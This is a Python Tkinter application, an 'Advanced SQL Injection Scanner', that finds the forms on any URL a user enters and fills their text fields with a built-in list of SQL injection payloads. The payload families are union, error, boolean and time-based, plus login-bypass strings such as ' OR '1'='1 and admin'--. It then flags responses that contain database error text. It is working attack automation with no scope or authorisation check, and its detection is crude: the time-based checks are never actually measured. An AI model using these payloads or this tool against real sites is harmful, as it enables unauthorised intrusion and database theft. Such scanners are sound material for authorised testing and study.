import os
import tkinter as tk
from tkinter import ttk, filedialog, messagebox
import threading
import requests
import webbrowser
from bs4 import BeautifulSoup
from urllib.parse import urljoin, urlparse, parse_qs
import time
import json
import re
from datetime import datetime

class AdvancedSQLIScanner:
    def __init__(self):
        self.root = tk.Tk()
        self.root.title("Advanced SQL Injection Scanner v2.0")
        self.root.geometry("1400x900")
        self.root.configure(bg="#1e1e1e")
        
        # Scanner state
        self.scanning = False
        self.results = []
        self.scan_stats = {"total": 0, "vulnerable": 0, "safe": 0, "errors": 0}
        
        # Comprehensive SQL injection payloads
        self.payloads = {
            "union_based": [
                "' UNION SELECT NULL--",
                "' UNION SELECT 1,2,3--",
                "' UNION SELECT user(),database(),version()--",
                "' UNION SELECT table_name FROM information_schema.tables--",
                "' UNION SELECT column_name FROM information_schema.columns--",
                "') UNION SELECT NULL,NULL,NULL--",
                "' UNION ALL SELECT NULL,NULL,NULL--"
            ],
            "error_based": [
                "' AND (SELECT COUNT(*) FROM information_schema.tables)>0--",
                "' AND (SELECT SUBSTRING(@@version,1,1))='5'--",
                "' AND 1=CONVERT(int, (SELECT @@version))--",
                "' AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT version()), 0x7e))--",
                "' AND (SELECT * FROM (SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--",
                "' OR (SELECT * FROM (SELECT COUNT(*),CONCAT(database(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--"
            ],
            "boolean_based": [
                "' AND 1=1--",
                "' AND 1=2--",
                "' OR 1=1--",
                "' OR 1=2--",
                "' AND 'a'='a'--",
                "' AND 'a'='b'--",
                "' AND (SELECT SUBSTRING(@@version,1,1))='5'--",
                "' AND (SELECT COUNT(*) FROM information_schema.tables)>0--"
            ],
            "time_based": [
                "' WAITFOR DELAY '00:00:05'--",
                "'; WAITFOR DELAY '00:00:05'--",
                "' OR SLEEP(5)--",
                "' AND SLEEP(5)--",
                "' OR pg_sleep(5)--",
                "' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--",
                "' OR BENCHMARK(1000000,MD5(1))--",
                "' OR IF(1=1,SLEEP(5),0)--",
                "'; SELECT SLEEP(5)--"
            ],
            "basic_auth_bypass": [
                "' OR '1'='1",
                "' OR 1=1--",
                "' OR 1=1#",
                "' OR 1=1/*",
                "') OR '1'='1",
                "') OR ('1'='1",
                "' OR 'x'='x",
                "' OR 'a'='a",
                "admin'--",
                "admin'#",
                "admin'/*"
            ]
        }
        
        self.setup_gui()
        
    def setup_gui(self):
        # Create notebook for tabs
        notebook = ttk.Notebook(self.root)
        notebook.pack(fill=tk.BOTH, expand=True, padx=10, pady=10)
        
        # Main Scanner Tab
        scanner_frame = tk.Frame(notebook, bg="#1e1e1e")
        notebook.add(scanner_frame, text="SQL Injection Scanner")
        
        # Results Tab
        results_frame = tk.Frame(notebook, bg="#1e1e1e")
        notebook.add(results_frame, text="Detailed Results")
        
        # Settings Tab
        settings_frame = tk.Frame(notebook, bg="#1e1e1e")
        notebook.add(settings_frame, text="Settings")
        
        self.setup_scanner_tab(scanner_frame)
        self.setup_results_tab(results_frame)
        self.setup_settings_tab(settings_frame)
        
    def setup_scanner_tab(self, parent):
        # Title
        title_label = tk.Label(parent, text="Advanced SQL Injection Scanner", 
                              font=("Arial", 24, "bold"), fg="#00ff00", bg="#1e1e1e")
        title_label.pack(pady=(20, 30))
        
        # URL Input Frame
        url_frame = tk.Frame(parent, bg="#1e1e1e")
        url_frame.pack(fill=tk.X, padx=20, pady=(0, 20))
        
        tk.Label(url_frame, text="Target URL:", font=("Arial", 14, "bold"), 
                fg="#ffffff", bg="#1e1e1e").pack(side=tk.LEFT)
        
        self.url_entry = tk.Entry(url_frame, font=("Arial", 12), width=60, bg="#2d2d2d", 
                                 fg="#ffffff", insertbackground="#ffffff")
        self.url_entry.pack(side=tk.LEFT, padx=(10, 10), fill=tk.X, expand=True)
        
        self.scan_button = tk.Button(url_frame, text="Start Comprehensive Scan", 
                                   command=self.start_comprehensive_scan, bg="#00aa00", 
                                   fg="white", font=("Arial", 12, "bold"), width=20)
        self.scan_button.pack(side=tk.RIGHT, padx=(10, 0))
        
        # Scan Options Frame
        options_frame = tk.LabelFrame(parent, text="Scan Options", font=("Arial", 12, "bold"),
                                    fg="#ffffff", bg="#1e1e1e")
        options_frame.pack(fill=tk.X, padx=20, pady=(0, 20))
        
        # Checkboxes for payload types
        self.payload_vars = {}
        payload_types = ["union_based", "error_based", "boolean_based", "time_based", "basic_auth_bypass"]
        
        for i, payload_type in enumerate(payload_types):
            var = tk.BooleanVar(value=True)
            self.payload_vars[payload_type] = var
            cb = tk.Checkbutton(options_frame, text=payload_type.replace("_", " ").title(),
                              variable=var, font=("Arial", 10), fg="#ffffff", bg="#1e1e1e",
                              selectcolor="#2d2d2d")
            cb.grid(row=0, column=i, padx=10, pady=10, sticky="w")
        
        # Progress Frame
        progress_frame = tk.LabelFrame(parent, text="Scan Progress", font=("Arial", 12, "bold"),
                                     fg="#ffffff", bg="#1e1e1e")
        progress_frame.pack(fill=tk.X, padx=20, pady=(0, 20))
        
        self.progress = ttk.Progressbar(progress_frame, mode='determinate')
        self.progress.pack(fill=tk.X, padx=10, pady=(10, 5))
        
        self.progress_label = tk.Label(progress_frame, text="Ready to scan", 
                                     font=("Arial", 11), fg="#ffffff", bg="#1e1e1e")
        self.progress_label.pack(pady=(0, 10))
        
        # Stats Frame
        stats_frame = tk.LabelFrame(parent, text="Scan Statistics", font=("Arial", 12, "bold"),
                                  fg="#ffffff", bg="#1e1e1e")
        stats_frame.pack(fill=tk.X, padx=20, pady=(0, 20))
        
        stats_inner = tk.Frame(stats_frame, bg="#1e1e1e")
        stats_inner.pack(fill=tk.X, padx=10, pady=10)
        
        self.stats_labels = {}
        stats_items = [("Total Tests", "total"), ("Vulnerable", "vulnerable"), 
                      ("Safe", "safe"), ("Errors", "errors")]
        
        for i, (label, key) in enumerate(stats_items):
            tk.Label(stats_inner, text=f"{label}:", font=("Arial", 10, "bold"),
                    fg="#ffffff", bg="#1e1e1e").grid(row=0, column=i*2, padx=(0, 5), sticky="e")
            self.stats_labels[key] = tk.Label(stats_inner, text="0", font=("Arial", 10),
                                            fg="#00ff00", bg="#1e1e1e")
            self.stats_labels[key].grid(row=0, column=i*2+1, padx=(0, 20), sticky="w")
        
        # Quick Results Frame
        quick_results_frame = tk.LabelFrame(parent, text="Quick Results", font=("Arial", 12, "bold"),
                                          fg="#ffffff", bg="#1e1e1e")
        quick_results_frame.pack(fill=tk.BOTH, expand=True, padx=20, pady=(0, 20))
        
        # Treeview for quick results
        columns = ("Type", "Payload", "Status", "Response Time", "Error Category")
        self.quick_tree = ttk.Treeview(quick_results_frame, columns=columns, show="headings", height=8)
        
        for col in columns:
            self.quick_tree.heading(col, text=col)
            self.quick_tree.column(col, width=120)
        
        # Scrollbars for quick results
        quick_v_scrollbar = ttk.Scrollbar(quick_results_frame, orient=tk.VERTICAL, command=self.quick_tree.yview)
        quick_h_scrollbar = ttk.Scrollbar(quick_results_frame, orient=tk.HORIZONTAL, command=self.quick_tree.xview)
        self.quick_tree.configure(yscrollcommand=quick_v_scrollbar.set, xscrollcommand=quick_h_scrollbar.set)
        
        self.quick_tree.pack(side=tk.LEFT, fill=tk.BOTH, expand=True)
        quick_v_scrollbar.pack(side=tk.RIGHT, fill=tk.Y)
        
    def setup_results_tab(self, parent):
        # Detailed results treeview
        tk.Label(parent, text="Detailed Scan Results", font=("Arial", 18, "bold"), 
                fg="#00ff00", bg="#1e1e1e").pack(pady=20)
        
        # Export buttons frame
        export_frame = tk.Frame(parent, bg="#1e1e1e")
        export_frame.pack(fill=tk.X, padx=20, pady=(0, 10))
        
        tk.Button(export_frame, text="Export to JSON", command=self.export_json,
                 bg="#0066cc", fg="white", font=("Arial", 10)).pack(side=tk.LEFT, padx=(0, 10))
        tk.Button(export_frame, text="Export to CSV", command=self.export_csv,
                 bg="#0066cc", fg="white", font=("Arial", 10)).pack(side=tk.LEFT)
        
        # Detailed results treeview
        detail_columns = ("Timestamp", "Payload Type", "Payload", "URL", "Method", 
                         "Vulnerable", "Error Category", "SQLi Type", "Response Time", "Status Code")
        self.detail_tree = ttk.Treeview(parent, columns=detail_columns, show="headings", height=20)
        
        for col in detail_columns:
            self.detail_tree.heading(col, text=col)
            self.detail_tree.column(col, width=100)
        
        # Scrollbars for detailed results
        detail_v_scrollbar = ttk.Scrollbar(parent, orient=tk.VERTICAL, command=self.detail_tree.yview)
        detail_h_scrollbar = ttk.Scrollbar(parent, orient=tk.HORIZONTAL, command=self.detail_tree.xview)
        self.detail_tree.configure(yscrollcommand=detail_v_scrollbar.set, xscrollcommand=detail_h_scrollbar.set)
        
        self.detail_tree.pack(side=tk.LEFT, fill=tk.BOTH, expand=True, padx=(20, 0), pady=(0, 20))
        detail_v_scrollbar.pack(side=tk.RIGHT, fill=tk.Y, pady=(0, 20))
        
    def setup_settings_tab(self, parent):
        tk.Label(parent, text="Scanner Settings", font=("Arial", 18, "bold"), 
                fg="#00ff00", bg="#1e1e1e").pack(pady=20)
        
        # Settings frame
        settings_inner = tk.Frame(parent, bg="#1e1e1e")
        settings_inner.pack(fill=tk.BOTH, expand=True, padx=20)
        
        # Timeout setting
        timeout_frame = tk.Frame(settings_inner, bg="#1e1e1e")
        timeout_frame.pack(fill=tk.X, pady=10)
        
        tk.Label(timeout_frame, text="Request Timeout (seconds):", font=("Arial", 12),
                fg="#ffffff", bg="#1e1e1e").pack(side=tk.LEFT)
        
        self.timeout_var = tk.StringVar(value="10")
        timeout_entry = tk.Entry(timeout_frame, textvariable=self.timeout_var, width=10,
                               bg="#2d2d2d", fg="#ffffff", insertbackground="#ffffff")
        timeout_entry.pack(side=tk.LEFT, padx=(10, 0))
        
        # Delay setting
        delay_frame = tk.Frame(settings_inner, bg="#1e1e1e")
        delay_frame.pack(fill=tk.X, pady=10)
        
        tk.Label(delay_frame, text="Delay between requests (seconds):", font=("Arial", 12),
                fg="#ffffff", bg="#1e1e1e").pack(side=tk.LEFT)
        
        self.delay_var = tk.StringVar(value="1")
        delay_entry = tk.Entry(delay_frame, textvariable=self.delay_var, width=10,
                             bg="#2d2d2d", fg="#ffffff", insertbackground="#ffffff")
        delay_entry.pack(side=tk.LEFT, padx=(10, 0))
        
    def find_all_forms(self, url):
        """Find all forms on the target URL"""
        try:
            response = requests.get(url, timeout=int(self.timeout_var.get()))
            soup = BeautifulSoup(response.text, 'html.parser')
            return soup.find_all('form')
        except Exception as e:
            print(f"Error finding forms: {e}")
            return []
    
    def extract_form_details(self, form, base_url):
        """Extract comprehensive form details"""
        action = form.get("action", "")
        method = form.get("method", "get").lower()
        inputs = form.find_all(["input", "textarea", "select"])
        
        form_details = {
            "action": urljoin(base_url, action) if action else base_url,
            "method": method,
            "inputs": []
        }
        
        for input_tag in inputs:
            input_type = input_tag.get("type", "text")
            name = input_tag.get("name")
            value = input_tag.get("value", "")
            
            if name:
                form_details["inputs"].append({
                    "type": input_type,
                    "name": name,
                    "value": value,
                    "tag": input_tag.name
                })
                
        return form_details
    
    def is_sql_injection(self, response_text, payload_type):
        """Enhanced SQL injection detection"""
        SQLI_ERRORS = {
            "mysql": ["mysql", "sql syntax", "sqlstate", "duplicate entry"],
            "postgresql": ["postgresql", "pg_", "psql"],
            "mssql": ["microsoft", "odbc", "sql server", "unclosed quotation"],
            "oracle": ["ora-", "oracle", "quoted string not properly terminated"],
            "sqlite": ["sqlite", "database is locked"],
            "generic": ["syntax error", "unexpected token", "unterminated string"]
        }
        
        text = response_text.lower()
        
        # Check for database-specific errors
        for db_type, errors in SQLI_ERRORS.items():
            if any(error in text for error in errors):
                return True, db_type
        
        # Check for time-based injection (if payload type is time_based)
        if payload_type == "time_based":
            # This would require measuring response time
            return False, "unknown"
        
        return False, "unknown"
    
    def extract_error_info(self, text, db_type="unknown"):
        """Enhanced error categorization"""
        text = text.lower()
        
        if "union" in text:
            return "Union Usage", "In-band (Union-Based)"
        elif any(word in text for word in ["syntax", "mysql", "postgresql", "oracle"]):
            return f"{db_type.title()} Error", "In-band (Error-Based)"
        elif "unexpected" in text or "unknown column" in text:
            return "Column/Token Error", "Inferential (Boolean-Based)"
        elif any(word in text for word in ["sleep", "benchmark", "waitfor", "delay"]):
            return "Time Delay Detected", "Inferential (Time-Based)"
        else:
            return "Generic SQL Error", "In-band (Error-Based)"
    
    def test_payload(self, form_details, payload, payload_type):
        """Test a single payload against a form"""
        start_time = time.time()
        
        data = {}
        for input_field in form_details["inputs"]:
            if input_field["type"] in ["text", "password", "email", "search"]:
                data[input_field["name"]] = payload
            else:
                data[input_field["name"]] = input_field["value"]
        
        try:
            if form_details["method"] == "post":
                response = requests.post(form_details["action"], data=data, 
                                       timeout=int(self.timeout_var.get()))
            else:
                response = requests.get(form_details["action"], params=data, 
                                      timeout=int(self.timeout_var.get()))
            
            response_time = round((time.time() - start_time) * 1000, 2)  # ms
            
            is_vulnerable, db_type = self.is_sql_injection(response.text, payload_type)
            
            if is_vulnerable:
                error_category, sqli_type = self.extract_error_info(response.text, db_type)
                status = "VULNERABLE"
                self.scan_stats["vulnerable"] += 1
            else:
                error_category, sqli_type = "-", "-"
                status = "SAFE"
                self.scan_stats["safe"] += 1
            
            result = {
                "timestamp": datetime.now().strftime("%H:%M:%S"),
                "payload_type": payload_type,
                "payload": payload,
                "url": form_details["action"],
                "method": form_details["method"].upper(),
                "vulnerable": status,
                "error_category": error_category,
                "sqli_type": sqli_type,
                "response_time": f"{response_time}ms",
                "status_code": response.status_code,
                "db_type": db_type
            }
            
        except Exception as e:
            result = {
                "timestamp": datetime.now().strftime("%H:%M:%S"),
                "payload_type": payload_type,
                "payload": payload,
                "url": form_details["action"],
                "method": form_details["method"].upper(),
                "vulnerable": "ERROR",
                "error_category": "Network Error",
                "sqli_type": "-",
                "response_time": "-",
                "status_code": str(e),
                "db_type": "unknown"
            }
            self.scan_stats["errors"] += 1
        
        self.scan_stats["total"] += 1
        return result
    
    def start_comprehensive_scan(self):
        """Start comprehensive SQL injection scan"""
        url = self.url_entry.get().strip()
        if not url:
            messagebox.showerror("Error", "Please enter a target URL.")
            return
            
        if not url.startswith("http://") and not url.startswith("https://"):
            url = "http://" + url
            
        # Reset scan state
        self.scanning = True
        self.results.clear()
        self.scan_stats = {"total": 0, "vulnerable": 0, "safe": 0, "errors": 0}
        
        # Clear previous results
        for tree in [self.quick_tree, self.detail_tree]:
            tree.delete(*tree.get_children())
        
        # Find all forms
        forms = self.find_all_forms(url)
        if not forms:
            messagebox.showerror("Error", "No forms found on the target URL.")
            return
        
        # Prepare payloads based on selected types
        selected_payloads = []
        for payload_type, var in self.payload_vars.items():
            if var.get():
                for payload in self.payloads[payload_type]:
                    selected_payloads.append((payload, payload_type))
        
        if not selected_payloads:
            messagebox.showerror("Error", "Please select at least one payload type.")
            return
        
        # Calculate total tests
        total_tests = len(forms) * len(selected_payloads)
        self.progress["maximum"] = total_tests
        self.progress["value"] = 0
        
        # Start scanning in separate thread
        scan_thread = threading.Thread(target=self.perform_comprehensive_scan, 
                                     args=(forms, selected_payloads, url))
        scan_thread.daemon = True
        scan_thread.start()
    
    def perform_comprehensive_scan(self, forms, payloads, base_url):
        """Perform the comprehensive scan"""
        test_count = 0
        
        for form in forms:
            form_details = self.extract_form_details(form, base_url)
            
            for payload, payload_type in payloads:
                if not self.scanning:
                    break
                    
                result = self.test_payload(form_details, payload, payload_type)
                self.results.append(result)
                
                # Update GUI
                self.update_gui_with_result(result)
                
                test_count += 1
                self.progress["value"] = test_count
                self.progress_label.config(text=f"Testing {test_count}/{len(payloads) * len(forms)}")
                
                # Update statistics
                self.update_statistics()
                
                # Delay between requests
                time.sleep(float(self.delay_var.get()))
        
        self.scanning = False
        self.show_scan_complete()
    
    def update_gui_with_result(self, result):
        """Update GUI with scan result"""
        # Add to quick results
        quick_values = (result["payload_type"], result["payload"][:30] + "...", 
                       result["vulnerable"], result["response_time"], result["error_category"])
        self.quick_tree.insert("", "end", values=quick_values)
        
        # Add to detailed results
        detail_values = (result["timestamp"], result["payload_type"], result["payload"],
                        result["url"], result["method"], result["vulnerable"],
                        result["error_category"], result["sqli_type"], 
                        result["response_time"], result["status_code"])
        self.detail_tree.insert("", "end", values=detail_values)
        
        # Color code vulnerable entries
        if result["vulnerable"] == "VULNERABLE":
            item_id = self.detail_tree.get_children()[-1]
            self.detail_tree.set(item_id, "Vulnerable", "🚨 VULNERABLE")
    
    def update_statistics(self):
        """Update scan statistics display"""
        for key, label in self.stats_labels.items():
            label.config(text=str(self.scan_stats[key]))
            if key == "vulnerable" and self.scan_stats[key] > 0:
                label.config(fg="#ff0000")  # Red for vulnerabilities
    
    def show_scan_complete(self):
        """Show scan completion message"""
        vuln_count = self.scan_stats["vulnerable"]
        total_count = self.scan_stats["total"]
        
        if vuln_count > 0:
            messagebox.showwarning("Scan Complete - Vulnerabilities Found!", 
                                 f"Scan completed!\n\n"
                                 f"🚨 {vuln_count} vulnerabilities found out of {total_count} tests\n"
                                 f"Safe: {self.scan_stats['safe']}\n"
                                 f"Errors: {self.scan_stats['errors']}")
        else:
            messagebox.showinfo("Scan Complete", 
                              f"Scan completed! No vulnerabilities found.\n"
                              f"Total tests: {total_count}")
    
    def export_json(self):
        """Export results to JSON"""
        if not self.results:
            messagebox.showwarning("No Data", "No scan results to export.")
            return
            
        filename = filedialog.asksaveasfilename(defaultextension=".json",
                                              filetypes=[("JSON files", "*.json")])
        if filename:
            with open(filename, 'w') as f:
                json.dump(self.results, f, indent=2)
            messagebox.showinfo("Export Complete", f"Results exported to {filename}")
    
    def export_csv(self):
        """Export results to CSV"""
        if not self.results:
            messagebox.showwarning("No Data", "No scan results to export.")
            return
            
        filename = filedialog.asksaveasfilename(defaultextension=".csv",
                                              filetypes=[("CSV files", "*.csv")])
        if filename:
            import csv
            with open(filename, 'w', newline='') as f:
                if self.results:
                    writer = csv.DictWriter(f, fieldnames=self.results[0].keys())
                    writer.writeheader()
                    writer.writerows(self.results)
            messagebox.showinfo("Export Complete", f"Results exported to {filename}")
    
    def run(self):
        """Run the application"""
        self.root.mainloop()

if __name__ == "__main__":
    scanner = AdvancedSQLIScanner()
    scanner.run()
